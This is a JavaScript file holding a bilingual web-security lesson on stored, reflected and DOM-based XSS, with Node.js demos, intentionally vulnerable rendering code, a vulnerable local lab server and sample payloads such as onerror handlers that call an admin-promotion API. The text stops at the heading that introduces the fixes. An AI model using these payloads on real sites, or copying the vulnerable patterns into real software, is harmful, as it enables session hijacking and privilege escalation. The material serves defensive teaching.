/**
 * web-security — Chapter 2 — Cross-site scripting (XSS) / Chương 2 — Cross-site scripting (XSS)
 * Soạn: Gemini 4 Neon (Antigravity) theo scratchpad agy-a-web-security/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200)
 * · soát kiến thức Claude Sonnet 5.5. Ghép bằng ghep.mjs 2026-11-29T12:41. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 2 — Cross-site scripting (XSS)|||Chương 2 — Cross-site scripting (XSS)",
  description: "Stored, reflected, DOM XSS và CSP.",
  lessons: [
    {
      title: "2.1 — Three kinds of XSS|||2.1 — Ba loại XSS",
      slug: "sec-2-1-cac-loai",
      type: "LESSON",
      isFreePreview: true,
      description: "Phân biệt Stored, Reflected và DOM-based XSS từ con số 0, thấy tận mắt hậu quả thật như Session Riding dù đã bật HttpOnly, rồi tự tay vá theo ngữ cảnh trên Node.js và Spring Boot.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.1 · Cross-site scripting (XSS)</span>
<h2>XSS happens when untrusted data runs as JavaScript inside another user's browser</h2>
<p class="lead">Chapter 1 showed what goes wrong when user input crosses from data into code on the <strong>server</strong> (SQL, NoSQL, shell commands). Chapter 2 flips to the other side of the wire: <strong>the victim's browser</strong>. In this lesson you will learn the root cause of Cross-Site Scripting (<strong>XSS</strong>, catalogued as <strong>CWE-79</strong> under <strong>A05:2025 Injection</strong>, formerly <strong>A03:2021 Injection</strong>), distinguish <strong>Stored</strong>, <strong>Reflected</strong>, and <strong>DOM-based XSS</strong>, see real-world impact far beyond <code>alert(1)</code> — including why <code>HttpOnly</code> cookies alone do not stop account takeover — and fix every variant with context-aware output encoding in Node.js and Spring Boot.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every XSS payload in this lesson runs strictly inside your own local Node.js scripts or a throwaway server bound to <code>127.0.0.1</code> on your own machine. Never inject test scripts into a school portal, a classmate's deployment, or any website you do not own and have written permission to test.</div>

<h3>What XSS really is: a sticky note read aloud as an official order</h3>
<p>Picture a university dormitory bulletin board. Students are allowed to pin sticky notes (<strong>data</strong>): <em>"Room B301 projector is fixed."</em> However, the building has one special rule: any card drawn with a red border is treated by the security guard as an <strong>official building announcement</strong> and read straight over the loudspeaker as a direct command. One day, a malicious student pins a sticky note with a red border saying: <em>"Everyone hand your room keycard to Desk #2 immediately."</em> The guard cannot tell who drew the red border, so he broadcasts the fake order with the full authority of building management.</p>
<p>A web browser is that exact guard. When your application builds an HTML document (or updates the live page in JavaScript) by gluing untrusted user input straight into HTML markup, the browser's HTML parser has <strong>no way to separate</strong> tags written by the developer (<strong>code / markup</strong>) from text typed by a user (<strong>data</strong>). A handful of punctuation characters — <code>&lt;</code>, <code>&gt;</code>, <code>"</code>, <code>'</code> — or a URL starting with <code>javascript:</code> lets user input draw its own "red border" and execute arbitrary JavaScript inside the victim's browser tab.</p>

<p><strong>Why does running JavaScript inside another site's tab matter so much?</strong> Browsers protect users with a foundational boundary called the <strong>Same-Origin Policy (SOP)</strong>. An <strong>origin</strong> is the exact trio of <code>scheme + host + port</code> (for example, <code>https://labflow.local:443</code>). Thanks to SOP, a script hosted on <code>https://evil.example</code> is blocked from reading the DOM of <code>https://labflow.local</code>, reading its <code>localStorage</code>, or inspecting authenticated API responses from <code>https://labflow.local</code>. <strong>XSS defeats SOP from the inside</strong>: because the attacker's script runs <em>inside</em> the HTML page served by <code>https://labflow.local</code>, the browser grants it every permission that <code>labflow.local</code> itself enjoys.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-1-cac-loai-a1.webp" alt="Three parallel paths illustrating Stored XSS passing through a database to multiple victims, Reflected XSS bouncing off a server via a malicious link, and DOM-based XSS bypassing the server and executing directly in browser JavaScript."></p>
<p><em>Above:</em> the three ways malicious JavaScript enters a victim's browser. Top lane (<strong>Stored XSS</strong>): the payload is saved in the database and delivered to every visitor who views that record. Middle lane (<strong>Reflected XSS</strong>): the payload rides in a crafted link, bounces off the server into the HTML response, and hits whoever clicks the link. Bottom lane (<strong>DOM-based XSS</strong>): the server sends a completely clean page, while client-side JavaScript copies untrusted data (such as the URL <code>#fragment</code>) straight into a dangerous browser API.</p>

<table>
  <thead>
    <tr>
      <th>Dimension</th>
      <th>Stored XSS (Persistent)</th>
      <th>Reflected XSS (Non-persistent)</th>
      <th>DOM-based XSS</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Where the payload lives</strong></td>
      <td>Persisted in a database, cache, file storage, or log viewer.</td>
      <td>Embedded inside a single HTTP request (URL query, path, or POST form).</td>
      <td>In a client-side source (<code>location.hash</code>, <code>location.search</code>, <code>postMessage</code>, <code>window.name</code>).</td>
    </tr>
    <tr>
      <td><strong>Does the server echo the payload into HTML?</strong></td>
      <td>Yes (or API returns raw JSON and frontend inserts it unsafely).</td>
      <td>Yes — the server inserts the request parameter straight into the HTML response.</td>
      <td><strong>No</strong> — the server can return 100% static, spotless HTML.</td>
    </tr>
    <tr>
      <td><strong>How the victim gets hit</strong></td>
      <td>Simply browsing a normal page (comments, profile, admin dashboard) — no special link needed.</td>
      <td>Clicking a crafted link or submitting a hidden form sent via chat, email, or phishing.</td>
      <td>Clicking a crafted link (often with <code>#...</code>) or interacting with a malicious tab/iframe.</td>
    </tr>
    <tr>
      <td><strong>Blast radius</strong></td>
      <td>Highest — one submission can infect hundreds or thousands of visitors, including admins.</td>
      <td>Targeted — hits each user who opens the malicious link.</td>
      <td>Targeted or persistent (if sourced from storage); hardest to spot in server logs or WAFs.</td>
    </tr>
  </tbody>
</table>

<h3>Type 1 — Stored XSS: the trap waiting inside your database</h3>
<p><strong>Stored XSS</strong> (also called <strong>Persistent XSS</strong>) happens when an application accepts untrusted input, stores it — typically in PostgreSQL, MySQL, SQLite, MongoDB, or an uploaded file — and later renders it unescaped to other users. Notice a crucial connection to Chapter 1: <strong>parameterized SQL queries stop SQL injection, NOT Stored XSS</strong>. A prepared statement happily stores <code>&lt;img src=x onerror="..."&gt;</code> as a harmless string in a <code>TEXT</code> column. The bomb only detonates later when that string is rendered into HTML without encoding.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Attacker submits payload</span><span class="lz-d">In LabFlow's room comments or booking note, Mallory posts <code>&lt;img src=x onerror="fetch('/api/admin/promote?u=mallory')"&gt;</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Database stores it faithfully</span><span class="lz-d">The backend uses a parameterized <code>INSERT</code>. No SQL error occurs; the raw HTML string is saved in the <code>comments</code> table.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Victim opens the normal page</span><span class="lz-d">An instructor or admin visits <code>/rooms/B301</code> or <code>/admin/bookings</code> — completely normal navigation, zero suspicious links.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Browser executes the payload</span><span class="lz-d">The page prints the stored string raw into HTML. Image <code>x</code> fails to load, firing <code>onerror</code> with the admin's logged-in session.</span></div>
</div>

<p><strong>What if the payload never renders on the attacker's own screen?</strong> That variant is called <strong>Blind Stored XSS</strong>. Imagine a student project's "Contact Support" form or a User-Agent header logged into an internal admin panel. The attacker submits a payload and only sees "Thank you for your feedback!" — nothing fires on their own screen. Hours later, a support agent or administrator opens the internal dashboard to review tickets, and the attacker's JavaScript silently executes inside the privileged admin portal. Always encode data rendered in <em>every</em> view, especially internal admin panels and log dashboards.</p>

<h3>Type 2 — Reflected XSS: a trap folded inside a legitimate-looking link</h3>
<p><strong>Reflected XSS</strong> happens when the server reads a value from an incoming HTTP request — such as a search term <code>?q=...</code>, a flash error message <code>?error=...</code>, or a username on a password-reset confirmation page — and echoes it straight back into the HTML response without encoding. Nothing is stored in the database; the payload exists only for the lifetime of that one request-response cycle.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Attacker finds an unescaped echo</span><span class="lz-d">The search page <code>/search?q=Lab</code> outputs <code>&lt;p&gt;No rooms matched: Lab&lt;/p&gt;</code> with zero HTML escaping.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Attacker crafts a real-domain link</span><span class="lz-d">Mallory builds <code>https://labflow.local/search?q=%3Csvg%20onload%3D%22...%22%3E</code> — notice the domain is 100% genuine.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Victim clicks the link</span><span class="lz-d">Mallory sends it in a class chat: "Hey, can you check why room search fails for me?" The victim clicks while logged in.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Server reflects, browser runs</span><span class="lz-d">The server echoes the decoded <code>&lt;svg onload="..."&gt;</code> directly into HTML. The victim's browser executes it inside <code>labflow.local</code>.</span></div>
</div>

<p><strong>A common student misconception — Reflected XSS vs. Self-XSS:</strong> beginners often dismiss Reflected XSS by saying, <em>"Only someone who types that weird code into the search bar would get hacked!"</em> That confuses Reflected XSS with <strong>Self-XSS</strong> (where a trick only works if the user pastes code into their own DevTools console or a non-shareable state). With Reflected XSS, the payload travels inside a clickable URL (for <code>GET</code>) or an auto-submitting hidden HTML form hosted on an attacker's page (for <code>POST</code>). Because the link points to the real website with a valid HTTPS padlock, busy students and employees click it all the time.</p>

<h3>Type 3 — DOM-based XSS: a spotless server, a broken client script</h3>
<p>In modern single-page apps and interactive frontends, the server often sends a static HTML shell plus a JavaScript bundle. The browser builds an in-memory tree of HTML elements called the <strong>DOM (Document Object Model)</strong>, and client-side JavaScript reads data from the page or URL to update that tree. <strong>DOM-based XSS</strong> occurs when client-side JavaScript reads attacker-controlled data from a <strong>Source</strong> and passes it directly into a dangerous execution API called a <strong>Sink</strong> without encoding or sanitization.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Untrusted Source</span><span class="lz-v">Where browser JS reads attacker-controlled strings: <code>location.hash</code>, <code>location.search</code>, <code>location.href</code>, <code>document.referrer</code>, <code>window.name</code>, or <code>window.addEventListener('message', ...)</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">2. Server visibility</span><span class="lz-v">Anything after <code>#</code> (<code>location.hash</code>) is <strong>never sent to the server</strong> in an HTTP request. Nginx access logs, Express middleware, and a server-side WAF never even see the payload.</span></div>
  <div class="lz-layer"><span class="lz-k">3. Dangerous Sink</span><span class="lz-v">Client code hands that string to an API that parses HTML or runs JS: <code>element.innerHTML</code>, <code>outerHTML</code>, <code>insertAdjacentHTML()</code>, <code>document.write()</code>, <code>eval()</code>, <code>new Function()</code>, or <code>location.href = userUrl</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">4. Execution in DOM</span><span class="lz-v">The browser parses the injected markup right inside the live DOM tree and fires the attacker's JavaScript — even though "View Page Source" shows 100% clean HTML.</span></div>
</div>

<p>In real browser JavaScript, the difference between a DOM XSS vulnerability and its fix is often a single property name (remember that the Node.js scripts in Demos 1 and 3 below only <em>simulate</em> this browser DOM behavior so you can run them from your terminal):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Real browser JavaScript (Node.js Demos 1 &amp; 3 below only simulate the browser DOM)</span>
const params = new URLSearchParams(location.hash.slice(1));
el.innerHTML = params.get('notice');   <span class="tok-comment">// VULNERABLE: parses HTML &amp; runs event handlers</span>
el.textContent = params.get('notice'); <span class="tok-comment">// FIXED: inserts a pure Text node — tags never execute</span></code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — Checking only "View Page Source" or relying on a server WAF completely misses DOM XSS.</strong> Right-click → <em>View Page Source</em> displays the raw HTML sent by the server, before client JavaScript runs. For a <code>location.hash</code> DOM XSS, that HTML is spotless, and server logs show a normal <code>GET /rooms/B301</code>. To catch DOM XSS, you must inspect the live DOM in DevTools (<em>Elements</em> tab) and trace Sources to Sinks in your frontend JavaScript.</p></div>

<h3>Real consequences of XSS — why it is never "just an alert box"</h3>
<p>Almost every beginner tutorial proves XSS by popping up <code>alert(1)</code>. That habit creates a dangerous blind spot: students think XSS is just an annoying popup. In reality, <code>alert(1)</code> is only a harmless <strong>Proof of Concept (PoC)</strong> demonstrating that the attacker controls JavaScript execution inside the victim's origin. Once an attacker can run arbitrary JavaScript inside your site, they can do <strong>everything the logged-in victim can do</strong>, invisibly, in milliseconds.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-1-cac-loai-a2.webp" alt="Illustration of four real-world impacts once malicious JavaScript runs inside a trusted browser origin: stealing tokens, riding an authenticated session to call admin APIs, injecting a fake login form, and self-propagating like a worm."></p>
<p><em>Above:</em> the browser padlock only proves the connection is encrypted; it does not protect against script running <em>inside</em> the page. From inside the origin, one XSS bug branches into four real attacks: exfiltrating tokens, riding the session to call privileged APIs, overlaying fake login forms, and self-propagating across users.</p>

<ul>
  <li><strong>1. Session and token theft:</strong> if a session cookie lacks the <code>HttpOnly</code> flag, <code>document.cookie</code> hands it straight to the attacker. Worse, many modern SPAs store JWTs in <code>localStorage</code> or <code>sessionStorage</code> — JavaScript in the same origin can read <code>localStorage.getItem('access_token')</code> with a single line and send it to an external server (we examine token storage trade-offs in <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a> and <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Lesson 4.3</a>).</li>
  <li><strong>2. Session Riding (acting as the victim EVEN WITH <code>HttpOnly</code> cookies):</strong> a classic mistake is thinking <code>HttpOnly</code> neutralizes XSS. <code>HttpOnly</code> only prevents JS from <em>reading the cookie text</em>. It does <strong>not</strong> stop JS inside the page from calling <code>fetch('/api/admin/promote', { method: 'POST', credentials: 'include', ... })</code> — the browser automatically attaches the <code>HttpOnly</code> session cookie! Even if the server enforces a CSRF token inside a <code>&lt;meta&gt;</code> tag or hidden field, same-origin XSS simply reads that CSRF token from the DOM and sends it along. In other words, <strong>XSS breaks CSRF protection too</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>).</li>
  <li><strong>3. Fake login overlays and keylogging (Credential Harvesting):</strong> injected JS can draw a pixel-perfect "Session expired — please re-enter your password" modal directly on top of the real URL (complete with valid HTTPS padlock) or attach an <code>input</code> event listener to capture passwords and payment details as the victim types.</li>
  <li><strong>4. Silent defacement and self-propagating XSS worms:</strong> on a payment or donation page, injected JS can swap the bank account number shown on screen. On a social platform, Stored XSS can automatically copy itself into every viewer's profile or post feed, turning one comment into a worm that spreads exponentially.</li>
  <li><strong>5. Internal admin takeover via Blind Stored XSS:</strong> a low-privilege student leaves a payload in a support ticket or display name; when an administrator opens the internal moderation console, the payload creates a new admin account or exports sensitive user tables silently in the background.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Trap — Treating <code>HttpOnly</code> cookies as a complete defence against XSS.</strong> Setting <code>HttpOnly</code> is an essential defence-in-depth layer (it stops an attacker from exporting the raw session cookie to reuse from another country after the victim closes the tab), so you should always enable it. However, as long as the victim's tab is open on the vulnerable page, XSS can still ride the session, read CSRF tokens from the DOM, change the victim's email/password, or promote an attacker account to admin. You must still fix the XSS itself.</p></div>

<h3>See all three XSS types and Session Riding run locally</h3>
<p>Let us run four self-contained Node.js scripts (Node.js ≥ 22.13 has <code>node:sqlite</code> built in — seeing an <code>ExperimentalWarning</code> is normal; Node 22.5–22.12 needs <code>--experimental-sqlite</code>). Zero packages to install, zero external network calls.</p>

<h4>Demo 1: Stored, Reflected, and DOM-based XSS side by side</h4>
<p>Watch three things closely in this script: (1) Stored XSS succeeds even though the SQL <code>INSERT</code> is 100% parameterized; (2) Reflected XSS echoes directly from the URL query without touching SQLite; (3) in DOM-based XSS, the path sent to the server is completely clean (<code>/rooms/B301</code>) because <code>#notice=...</code> never leaves the browser. Because Node.js has no browser DOM engine, <code>clientDomScriptUnsafe</code> simulates the real browser line <code>el.innerHTML = params.get('notice')</code> using <code>String.replace</code> (you can also run the real browser lab on <code>127.0.0.1:18521</code> right after Demo 2).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as 01-ba-loai-xss-lo-hong.mjs and run: node 01-ba-loai-xss-lo-hong.mjs</span>
import { DatabaseSync } from 'node:sqlite';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE comments (
    id INTEGER PRIMARY KEY,
    room_code TEXT NOT NULL,
    author TEXT NOT NULL,
    body TEXT NOT NULL
  );
&#96;);

<span class="tok-comment">// Parameterized INSERT prevents SQLi — but does NOT stop Stored XSS!</span>
const insertComment = db.prepare(
  'INSERT INTO comments (room_code, author, body) VALUES (?, ?, ?)'
);
const listComments = db.prepare(
  'SELECT author, body FROM comments WHERE room_code = ? ORDER BY id'
);

<span class="tok-comment">// Helper that detects unescaped executable tags/handlers in rendered HTML</span>
function detectExecutableMarkup(html) {
  const findings = [];
  const scriptRe = /&lt;script&#92;b[^&gt;]*&gt;([&#92;s&#92;S]*?)&lt;&#92;/script&gt;/gi;
  for (const m of html.matchAll(scriptRe)) {
    findings.push('script tag: ' + m[0]);
  }
  const eventRe = /&lt;([a-z][a-z0-9]*)&#92;b[^&gt;]*&#92;s(on[a-z]+)&#92;s*=&#92;s*(?:"([^"]*)"|'([^']*)'|([^&#92;s&gt;]+))/gi;
  for (const m of html.matchAll(eventRe)) {
    const val = m[3] ?? m[4] ?? m[5] ?? '';
    findings.push(&#96;&lt;&#36;{m[1]}&gt; event &#36;{m[2]}="&#36;{val}"&#96;);
  }
  return findings;
}

<span class="tok-comment">// 1. STORED XSS: saved in DB, then concatenated raw into HTML for every visitor</span>
function renderRoomPageUnsafe(roomCode) {
  const rows = listComments.all(roomCode);
  const items = rows.map((r) =&gt; &#96;&lt;li&gt;&lt;b&gt;&#36;{r.author}:&lt;/b&gt; &#36;{r.body}&lt;/li&gt;&#96;).join('');
  return &#96;&lt;h1&gt;Room &#36;{roomCode}&lt;/h1&gt;&lt;ul&gt;&#36;{items}&lt;/ul&gt;&#96;;
}

<span class="tok-comment">// 2. REFLECTED XSS: query param reflected straight into HTML (never stored in DB)</span>
function renderSearchPageUnsafe(requestUrl) {
  const url = new URL(requestUrl);
  const q = url.searchParams.get('q') ?? '';
  return &#96;&lt;p&gt;No rooms matched: &#36;{q}&lt;/p&gt;&#96;;
}

<span class="tok-comment">// 3. DOM-BASED XSS: server sends clean static HTML; browser JS reads location.hash -&gt; innerHTML</span>
function serverStaticRoomShell(requestUrl) {
  const url = new URL(requestUrl);
  <span class="tok-comment">// HTTP requests NEVER carry the #fragment (hash) to the server!</span>
  const sentToServer = url.pathname + url.search;
  const html = '&lt;div id="notice-banner"&gt;&lt;/div&gt;';
  return { sentToServer, html };
}

function clientDomScriptUnsafe(fullBrowserUrl, initialHtml) {
  const url = new URL(fullBrowserUrl);
  const hashParams = new URLSearchParams(url.hash.replace(/^#/, ''));
  const notice = hashParams.get('notice') ?? '';
  <span class="tok-comment">// Simulates the browser DOM sink (el.innerHTML = notice) because Node.js has no DOM</span>
  return initialHtml.replace('&lt;div id="notice-banner"&gt;&lt;/div&gt;', &#96;&lt;div id="notice-banner"&gt;&#36;{notice}&lt;/div&gt;&#96;);
}

console.log('=== 1. STORED XSS (saved in SQLite, runs for every viewer) ===');
insertComment.run('B301', 'cuong', 'May chieu phong B301 hoat dong tot.');
insertComment.run('B301', 'mallory', '&lt;img src=x onerror="fetch(&#92;'/api/admin/promote?u=mallory&#92;')"&gt;');
const storedHtml = renderRoomPageUnsafe('B301');
console.log('[HTML]   ', storedHtml);
console.log('[RESULT] ', detectExecutableMarkup(storedHtml));

console.log('&#92;n=== 2. REFLECTED XSS (lives only in the malicious link) ===');
const reflectedUrl = 'http://127.0.0.1:18521/search?q=' + encodeURIComponent('&lt;svg onload="stealSession()"&gt;');
const reflectedHtml = renderSearchPageUnsafe(reflectedUrl);
console.log('[URL]    ', reflectedUrl);
console.log('[HTML]   ', reflectedHtml);
console.log('[RESULT] ', detectExecutableMarkup(reflectedHtml));

console.log('&#92;n=== 3. DOM-BASED XSS (server never sees #hash; browser JS creates the bug) ===');
const domUrl = 'http://127.0.0.1:18521/rooms/B301#notice=' + encodeURIComponent('&lt;img src=x onerror="exfilToken()"&gt;');
const serverSide = serverStaticRoomShell(domUrl);
console.log('[SENT TO SERVER] ', serverSide.sentToServer);
console.log('[SERVER HTML]    ', serverSide.html);
console.log('[SERVER CHECK]   ', detectExecutableMarkup(serverSide.html));
const domAfterJs = clientDomScriptUnsafe(domUrl, serverSide.html);
console.log('[DOM AFTER JS]   ', domAfterJs);
console.log('[BROWSER CHECK]  ', detectExecutableMarkup(domAfterJs));

db.close();</code></pre>

<div class="out">=== 1. STORED XSS (saved in SQLite, runs for every viewer) ===
[HTML]    &lt;h1&gt;Room B301&lt;/h1&gt;&lt;ul&gt;&lt;li&gt;&lt;b&gt;cuong:&lt;/b&gt; May chieu phong B301 hoat dong tot.&lt;/li&gt;&lt;li&gt;&lt;b&gt;mallory:&lt;/b&gt; &lt;img src=x onerror="fetch('/api/admin/promote?u=mallory')"&gt;&lt;/li&gt;&lt;/ul&gt;
[RESULT]  [ &#96;&lt;img&gt; event onerror="fetch('/api/admin/promote?u=mallory')"&#96; ]

=== 2. REFLECTED XSS (lives only in the malicious link) ===
[URL]     http://127.0.0.1:18521/search?q=%3Csvg%20onload%3D%22stealSession()%22%3E
[HTML]    &lt;p&gt;No rooms matched: &lt;svg onload="stealSession()"&gt;&lt;/p&gt;
[RESULT]  [ '&lt;svg&gt; event onload="stealSession()"' ]

=== 3. DOM-BASED XSS (server never sees #hash; browser JS creates the bug) ===
[SENT TO SERVER]  /rooms/B301
[SERVER HTML]     &lt;div id="notice-banner"&gt;&lt;/div&gt;
[SERVER CHECK]    []
[DOM AFTER JS]    &lt;div id="notice-banner"&gt;&lt;img src=x onerror="exfilToken()"&gt;&lt;/div&gt;
[BROWSER CHECK]   [ '&lt;img&gt; event onerror="exfilToken()"' ]</div>

<p>Look at section 3 of that output: <code>[SENT TO SERVER] /rooms/B301</code> and <code>[SERVER CHECK] []</code>. The server did nothing wrong while generating HTML, yet <code>[BROWSER CHECK]</code> catches a live <code>onerror</code> handler inside the DOM. Also notice how the attacker did not need a single <code>&lt;script&gt;</code> tag in any of the three cases — <code>&lt;img src=x onerror=...&gt;</code> and <code>&lt;svg onload=...&gt;</code> execute JavaScript without writing the word <code>script</code> at all. In fact, per the HTML5 specification, a <code>&lt;script&gt;</code> tag inserted dynamically via <code>innerHTML</code> is <strong>not executed</strong> by browsers — which fools many beginners who test <code>el.innerHTML = "&lt;script&gt;alert(1)&lt;/script&gt;"</code>, see nothing run, and wrongly assume their code is safe — whereas event handlers on <code>&lt;img&gt;</code> or <code>&lt;svg&gt;</code> <em>do</em> execute immediately, so any filter that only blocks <code>&lt;script&gt;</code> is never enough.</p>

<h4>Demo 2: Real impact — stealing tokens AND riding an <code>HttpOnly</code> + CSRF-protected admin session</h4>
<p>This script proves why XSS is a critical vulnerability even on an application that uses <code>HttpOnly</code> cookies and CSRF tokens. Watch Scenario B closely: <code>document.cookie</code> returns an empty string, yet Mallory still escalates her account from <code>student</code> to <code>admin</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as 02-hau-qua-that-session-riding.mjs and run: node 02-hau-qua-that-session-riding.mjs</span>
import { DatabaseSync } from 'node:sqlite';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (
    email TEXT PRIMARY KEY,
    role TEXT NOT NULL
  );
  INSERT INTO users (email, role) VALUES
    ('admin@labflow.local', 'admin'),
    ('mallory@labflow.local', 'student');
&#96;);

<span class="tok-comment">// Simulated server state for admin's active login session</span>
const sessions = new Map([
  ['sid_admin_9f3c2a', { email: 'admin@labflow.local', csrfToken: 'csrf_7b4e1d' }],
]);

<span class="tok-comment">// Protected admin API: requires BOTH valid session cookie AND matching X-CSRF-Token header</span>
function serverPromoteEndpoint(req) {
  const session = sessions.get(req.cookies.sid);
  if (!session) return { status: 401, body: { error: 'Unauthenticated' } };
  if (req.headers['x-csrf-token'] !== session.csrfToken) {
    return { status: 403, body: { error: 'Invalid CSRF token' } };
  }
  const actor = db.prepare('SELECT role FROM users WHERE email = ?').get(session.email);
  if (actor?.role !== 'admin') return { status: 403, body: { error: 'Admin only' } };

  db.prepare("UPDATE users SET role = 'admin' WHERE email = ?").run(req.body.targetEmail);
  return { status: 200, body: { ok: true, promoted: req.body.targetEmail } };
}

<span class="tok-comment">// Simulated browser tab logged into https://labflow.local as admin</span>
function createVictimBrowser({ httpOnlyCookie, jwtInLocalStorage }) {
  const cookieJar = {
    sid: { value: 'sid_admin_9f3c2a', httpOnly: httpOnlyCookie },
  };
  const localStorage = jwtInLocalStorage ? { access_token: 'eyJhbGciOiJIUzI1NiJ9.admin.sig' } : {};
  <span class="tok-comment">// CSRF token embedded in the HTML page so legitimate frontend JS can send it</span>
  const domMetaCsrf = 'csrf_7b4e1d';

  return {
    <span class="tok-comment">// JS can only read cookies where httpOnly === false</span>
    readDocumentCookie() {
      return Object.entries(cookieJar)
        .filter(([, c]) =&gt; !c.httpOnly)
        .map(([k, c]) =&gt; &#96;&#36;{k}=&#36;{c.value}&#96;)
        .join('; ');
    },
    readLocalStorage(key) {
      return localStorage[key] ?? null;
    },
    readDomCsrfMeta() {
      return domMetaCsrf;
    },
    <span class="tok-comment">// Same-origin fetch automatically attaches ALL origin cookies, INCLUDING HttpOnly!</span>
    sameOriginPost(path, headers, body) {
      const attachedCookies = Object.fromEntries(
        Object.entries(cookieJar).map(([k, c]) =&gt; [k, c.value])
      );
      if (path === '/api/admin/promote') {
        return serverPromoteEndpoint({ cookies: attachedCookies, headers, body });
      }
      return { status: 404, body: { error: 'Not found' } };
    },
  };
}

console.log('=== Scenario A: Non-HttpOnly cookie + JWT in localStorage ===');
const browserA = createVictimBrowser({ httpOnlyCookie: false, jwtInLocalStorage: true });
console.log('[XSS reads document.cookie]       ', browserA.readDocumentCookie());
console.log('[XSS reads localStorage token]    ', browserA.readLocalStorage('access_token'));

console.log('&#92;n=== Scenario B: HttpOnly cookie + CSRF token protection enabled ===');
const browserB = createVictimBrowser({ httpOnlyCookie: true, jwtInLocalStorage: false });
console.log('[Users BEFORE XSS]                ', JSON.stringify(db.prepare('SELECT * FROM users ORDER BY email').all()));
console.log('[XSS tries document.cookie]       ', JSON.stringify(browserB.readDocumentCookie()));
console.log('[XSS tries localStorage token]    ', JSON.stringify(browserB.readLocalStorage('access_token')));

<span class="tok-comment">// Even without reading the cookie string, XSS rides the admin session directly inside the browser!</span>
const stolenCsrf = browserB.readDomCsrfMeta();
console.log('[XSS reads CSRF token from DOM]   ', stolenCsrf);
const res = browserB.sameOriginPost(
  '/api/admin/promote',
  { 'x-csrf-token': stolenCsrf },
  { targetEmail: 'mallory@labflow.local' }
);
console.log('[XSS calls /api/admin/promote]    ', JSON.stringify(res));
console.log('[Users AFTER XSS]                 ', JSON.stringify(db.prepare('SELECT * FROM users ORDER BY email').all()));

db.close();</code></pre>

<div class="out">=== Scenario A: Non-HttpOnly cookie + JWT in localStorage ===
[XSS reads document.cookie]        sid=sid_admin_9f3c2a
[XSS reads localStorage token]     eyJhbGciOiJIUzI1NiJ9.admin.sig

=== Scenario B: HttpOnly cookie + CSRF token protection enabled ===
[Users BEFORE XSS]                 [{"email":"admin@labflow.local","role":"admin"},{"email":"mallory@labflow.local","role":"student"}]
[XSS tries document.cookie]        ""
[XSS tries localStorage token]     null
[XSS reads CSRF token from DOM]    csrf_7b4e1d
[XSS calls /api/admin/promote]     {"status":200,"body":{"ok":true,"promoted":"mallory@labflow.local"}}
[Users AFTER XSS]                  [{"email":"admin@labflow.local","role":"admin"},{"email":"mallory@labflow.local","role":"admin"}]</div>

<p>Read the final line again: <code>"email":"mallory@labflow.local","role":"admin"</code> — accomplished with zero access to <code>document.cookie</code> and zero tokens in <code>localStorage</code>. That is why every security engineer treats a single XSS on an admin page as equivalent to full admin compromise.</p>

<h4>Optional browser experiment on your own laptop (<code>127.0.0.1:18521</code>)</h4>
<p>If you want to watch a real browser's DevTools execute Stored, Reflected, and DOM XSS live, save the short server below as <code>xss-browser-lab.mjs</code> and run <code>node xss-browser-lab.mjs</code> on your own machine, then open <code>http://127.0.0.1:18521/rooms#notice=%3Cimg%20src%3Dx%20onerror%3D%22document.title%3D'DOM-XSS'%22%3E</code> and compare <em>View Page Source</em> with the <em>Elements</em> tab (press <code>Ctrl+C</code> when done). <em>(This snippet is illustrative and not executed inside this lesson's automated capture; it demonstrates the same mechanism as Demo 1 inside a live browser.)</em></p>

<pre><code class="language-javascript"><span class="tok-comment">// Optional local browser lab — bind ONLY to 127.0.0.1, never 0.0.0.0!</span>
import http from 'node:http';

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1:18521');
  const q = url.searchParams.get('q') ?? '';
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  res.end(&#96;&lt;!doctype html&gt;&lt;html&gt;&lt;body&gt;
    &lt;h2&gt;Local XSS Lab (127.0.0.1 only)&lt;/h2&gt;
    &lt;p&gt;Reflected query: &#36;{q}&lt;/p&gt;
    &lt;div id="notice"&gt;&lt;/div&gt;
    &lt;script&gt;
      const params = new URLSearchParams(location.hash.slice(1));
      if (params.has('notice')) {
        // DELIBERATELY VULNERABLE DOM SINK: innerHTML
        document.getElementById('notice').innerHTML = params.get('notice');
      }
    &lt;/script&gt;
  &lt;/body&gt;&lt;/html&gt;&#96;);
});

server.listen(18521, '127.0.0.1', () =&gt; {
  console.log('Local XSS lab running at http://127.0.0.1:18521 (Ctrl+C to stop)');
});</code></pre>

<h3>Fixing all three kinds of XSS: context-aware encoding and safe DOM APIs</h3>
